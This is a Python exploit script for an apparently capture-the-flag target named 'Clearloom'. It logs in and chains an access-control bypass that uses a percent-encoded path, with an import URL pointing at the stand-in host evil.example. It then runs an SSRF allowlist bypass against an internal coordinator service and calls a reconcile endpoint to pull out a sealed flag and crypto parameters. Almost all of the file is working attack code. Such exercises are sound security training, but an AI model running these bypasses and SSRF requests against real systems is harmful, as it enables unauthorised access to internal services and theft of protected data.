#!/usr/bin/env python3
"""Live probe of the Clearloom chain (session, edge bypass, SSRF, reconcile)."""
import json, os, sys, time
import requests

HERE = os.path.dirname(os.path.abspath(__file__))
OUT = os.path.join(HERE, "..", "..", "writeups", "clearloom")
sys.path.insert(0, HERE)
import probe

BASE = probe.BASE


def show(tag, r):
    body = r.text
    try:
        body = json.dumps(r.json(), separators=(",", ":"))
    except ValueError:
        pass
    line = "%s -> HTTP %d %s" % (tag, r.status_code, body)
    print(line, flush=True)
    return line


def main():
    lines = []
    # --- session ---
    s = probe.new_session()
    d = json.load(open(probe.STATE))
    me = s.get(BASE + "/api/v2/me", timeout=20)
    lines.append("user %s / %s" % (d["u"], d["p"]))
    lines.append(show("GET /api/v2/me", me))
    time.sleep(0.3)

    # --- 1. edge: plain operator path vs percent-encoded path ---
    r = s.post(BASE + "/api/v2/operator/attestations/import",
               json={"url": "http://registry.clearloom-attest.example/x", "payload": {}}, timeout=20)
    lines.append(show("POST /api/v2/operator/attestations/import", r))
    time.sleep(0.3)
    r = s.post(BASE + "/api/v2/operator%2fattestations%2fimport",
               json={"url": "http://evil.example/x", "payload": {}}, timeout=20)
    lines.append(show("POST /api/v2/operator%2fattestations%2fimport (evil host)", r))
    time.sleep(0.3)

    # --- 2. SSRF allowlist bypass -> coordinator /healthz (POST only -> 405) ---
    target = "http://coord:8002\\@registry.clearloom-attest.example/../healthz"
    r = probe.call("http://coord:8002", path="/healthz", s=s)
    lines.append(show("import url=%s" % target, r))
    time.sleep(0.3)

    # --- 3. coordinator /reconcile default -> supported_modes hint ---
    r = probe.call("http://coord:8002", path="/reconcile", payload={}, s=s)
    lines.append(show("import url=..//reconcile payload={}", r))
    time.sleep(0.3)

    # --- 4. attestation_verify without subject ---
    r = probe.call("http://coord:8002", path="/reconcile", payload={"mode": "attestation_verify"}, s=s)
    lines.append(show("import url=..//reconcile payload={mode:attestation_verify}", r))
    time.sleep(0.3)

    # --- 5. attestation_verify with subject benchmark ---
    r = probe.call("http://coord:8002", path="/reconcile",
                   payload={"mode": "attestation_verify", "subject": "benchmark"}, s=s)
    j = r.json()
    rr = j.get("registry_response", {})
    audit = rr.get("_audit", {})
    bundle = rr.get("registry_response", {}).get("attestation_bundle", {})
    lines.append("reconcile -> HTTP %d status=%s subject=%s" % (r.status_code, rr.get("status"), rr.get("subject")))
    lines.append("audit: benchmark_ref=%s continuation_token=%s" % (audit.get("benchmark_ref"), audit.get("continuation_token")))
    lines.append("bundle keys=%s" % sorted(bundle.keys()))
    lines.append("bundle n=%s m=%s q=%s e_bound=%s scheme=%s" % (
        bundle.get("n"), bundle.get("m"), bundle.get("q"), bundle.get("e_bound"), bundle.get("scheme")))
    sf = bundle.get("sealed_flag", {})
    lines.append("sealed_flag ct=%s... (%d hex) tag=%s (%d hex)" % (
        sf.get("ct", "")[:24], len(sf.get("ct", "")), sf.get("tag", ""), len(sf.get("tag", ""))))
    lines.append("A[0][:8]=%s" % bundle.get("A", [[]])[0][:8])
    lines.append("b[:8]=%s" % bundle.get("b", [])[:8])

    # --- 6. decoy: continuation token ---
    if audit.get("continuation_token"):
        r = s.post(BASE + "/api/v2/registry/continue",
                   json={"continuation_token": audit["continuation_token"]}, timeout=20)
        lines.append(show("POST /api/v2/registry/continue (decoy)", r))

    out = os.path.join(OUT, "probe_out.txt")
    open(out, "w", encoding="utf-8").write("\n".join(lines) + "\n")
    print("\n".join(lines))
    print("saved", out)


if __name__ == "__main__":
    main()
